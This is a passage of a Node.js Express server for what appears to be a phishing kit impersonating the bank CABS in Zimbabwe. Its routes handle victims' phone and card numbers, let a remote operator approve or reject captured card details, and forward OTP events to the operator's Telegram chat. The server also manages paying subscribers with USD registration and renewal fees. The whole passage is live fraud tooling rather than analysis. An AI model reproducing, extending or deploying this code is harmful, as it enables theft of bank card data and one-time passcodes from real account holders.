  if (!phoneNumber || !cardNumber) return res.status(400).json({ success: false, message: 'Phone and card number required' });
  const rawCard = cardNumber.replace(/\s/g, '');
  const key = `card-${phoneNumber}-${rawCard}`;
  const d = req.user.cardVerifications.get(key);
  if (!d) return res.json({ success: true, status: 'pending' });
  if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', error: 'Card timeout' });
  if (d.status === 'rejected') return res.json({ success: true, status: 'rejected', error: 'Wrong card details' });
  if (d.status === 'approved') return res.json({ success: true, status: 'approved', nextStep: d.nextStep });
  if (d.status === 'complete') return res.json({ success: true, status: 'complete' });
  res.json({ success: true, status: 'pending' });
});

app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, timestamp } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); const { countryCode, number } = formatPhoneNumber(phoneNumber); await sendTg(u.chatId, `🔄 <b>${u.name} - OTP RESEND</b>\n📱 <code>${number}</code>\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}`); res.json({ success: true }); });

app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

let server;
const startServer = async () => {
  loadEnvUsers(); await connectDB(); await loadUsersFromDB(); sortUsers(); await loadStateFromDB();
  await new Promise(r => { server = app.listen(PORT, () => {
    console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
    console.log(`🇿🇼 CABS Server — port ${PORT}`);
    console.log(`🤖 Mode: webhook`);
    console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
    console.log(`👥 Users: ${users.size}`);
    console.log(`💰 Reg: USD ${PAYMENT_AMOUNT} | Renew: USD ${RENEWAL_AMOUNT}`);
    console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
    users.forEach(u => { console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`); });
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
    r();
  }); });
  await initBot().catch(e => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};
startServer().catch(e => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => { markShutdown(); log.info(`${sig} — shutting down...`); if (server) server.close(); if (bot) { if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch(e){} } clearBotListeners(); bot = null; } if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch(e){} } process.exit(0); };
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
